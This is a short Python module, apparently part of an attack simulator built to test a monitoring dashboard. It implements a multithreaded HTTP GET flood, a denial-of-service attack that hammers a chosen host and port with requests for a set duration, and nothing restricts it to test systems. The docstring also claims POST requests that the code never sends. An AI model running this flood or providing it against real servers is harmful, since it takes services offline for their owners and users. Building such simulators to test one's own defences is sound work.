"""
simulator/http_flood.py
HTTP flood — sends rapid GET/POST requests using Python threads.
No raw sockets needed; works without root/admin.
"""

import threading
import time
import random
import requests


def run(target: str, port: int, rate: int, duration: int,
        stop_event: threading.Event, thread_count: int = 50):
    """
    target   : IP or hostname of the server
    port     : target port
    rate     : approximate requests/second total (across all threads)
    duration : seconds (0 = run until stop_event)
    """
    base_url = f"http://{target}:{port}"
    paths    = ["/", "/api/stats", "/api/attacks", "/index.html"]
    delay    = max(0.001, thread_count / rate)   # per-thread sleep

    if duration > 0:
        threading.Timer(duration, stop_event.set).start()

    def _worker():
        session = requests.Session()
        while not stop_event.is_set():
            try:
                session.get(f"{base_url}{random.choice(paths)}", timeout=1)
            except Exception:
                pass
            time.sleep(delay)

    threads = [threading.Thread(target=_worker, daemon=True) for _ in range(thread_count)]
    for t in threads:
        t.start()
    print(f"[HTTP Flood] 🔴 {thread_count} threads → {target}:{port} at ~{rate} req/s")
    for t in threads:
        t.join()
